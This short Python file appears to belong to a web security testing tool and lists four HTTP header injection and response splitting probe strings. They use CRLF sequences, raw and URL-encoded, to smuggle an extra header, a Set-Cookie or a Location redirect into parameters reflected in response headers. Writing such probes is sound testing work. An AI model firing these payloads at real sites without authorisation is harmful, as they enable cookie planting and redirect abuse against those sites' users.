# payloads/headerinj.py
"""
HTTP Header Injection / Response Splitting probes (safe).
Useful when parameters are copied into headers (e.g., Location, Set-Cookie, X- headers).
"""

header_injection_payloads = [
    "test\r\nX-Injected-Header: injected",
    "value%0d%0aX-Test: injected",
    "%0D%0ASet-Cookie:%20hi=1",
    "%0D%0ALocation:%20//example.com",
]
